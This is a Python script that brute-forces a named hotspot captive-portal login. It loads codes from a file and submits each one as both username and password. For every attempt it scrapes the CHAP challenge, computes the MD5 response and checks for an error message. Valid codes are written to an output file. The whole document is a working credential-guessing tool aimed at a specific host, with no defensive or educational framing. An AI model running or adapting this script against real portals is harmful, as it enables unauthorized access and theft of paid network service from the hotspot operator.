import re
import hashlib
import requests
import os
from bs4 import BeautifulSoup

TARGET_URL = "http://www.kyawcopier.hotspot.com/login"

import os

# Path to your file
FILE_PATH = "codes.txt"

def load_credentials(file_path):
    """
    Reads a file with one code per line and creates (code, code) tuples.
    """
    if not os.path.exists(file_path):
        raise FileNotFoundError(f"Could not find the file: {file_path}")

    pairs = []
    with open(file_path, "r", encoding="utf-8") as file:
        for line in file:
            # strip() removes trailing newlines (\n) and extra whitespace
            code = line.strip()
            if code:  # Ignores empty lines
                pairs.append((code, code))  # Password is same as username
                
    return pairs

def check_credentials(session, username, password):
    """
    Handles a single challenge-response cycle for a given username and password.
    Returns True if login succeeds, False otherwise.
    """
    # 1. Clear previous session cookies to get a fresh CHAP challenge
    session.cookies.clear()

    # 2. Fetch the login page for the fresh challenge
    response = session.get(TARGET_URL)
    html_content = response.text

    match = re.search(r"hexMD5\('([^']+)'\s*\+\s*document\.login\.password\.value\s*\+\s*'([^']+)'\)", html_content)
    if not match:
        raise ValueError("Could not parse CHAP ID or challenge string from page.")

    chap_id_str = match.group(1)
    challenge_str = match.group(2)

    # 3. Convert octal escape sequences into raw bytes
    chap_id_bytes = chap_id_str.encode('latin1').decode('unicode-escape').encode('latin1')
    challenge_bytes = challenge_str.encode('latin1').decode('unicode-escape').encode('latin1')

    # 4. Compute MD5 Hash
    payload_bytes = chap_id_bytes + password.encode('utf-8') + challenge_bytes
    hashed_password = hashlib.md5(payload_bytes).hexdigest()

    # 5. Submit POST request
    post_data = {
        'username': username,
        'password': hashed_password,
        'dst': '',
        'popup': 'true'
    }
    
    post_response = session.post(TARGET_URL, data=post_data)

    # 6. Parse response
    soup = BeautifulSoup(post_response.text, 'html.parser')
    error_div = soup.find('div', class_='error')

    if error_div and error_div.text.strip():
        return False
    return True
    
    
if __name__ == "__main__":
    # Load pairs dynamically from file
    CREDENTIAL_PAIRS = load_credentials(FILE_PATH)
    print(f"[+] Loaded {len(CREDENTIAL_PAIRS)} pairs from {FILE_PATH}\n")

    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"
    })

    results = {"valid": [], "invalid": []}

    for username, password in CREDENTIAL_PAIRS:
        try:
            is_valid = check_credentials(session, username, password)
            if is_valid:
                print(f"[+] VALID: {username}")
                results["valid"].append(username)
            else:
                print(f"[-] INVALID: {username}")
                results["invalid"].append(username)
        except Exception as e:
            print(f"[!] ERROR testing {username}: {e}")

    # Save valid codes to a separate output file
    with open("valid_codes.txt", "w", encoding="utf-8") as f:
        for code in results["valid"]:
            f.write(f"{code}\n")

    print("\n--- Summary ---")
    print(f"Valid: {len(results['valid'])} (saved to valid_codes.txt)")
    print(f"Invalid: {len(results['invalid'])}")





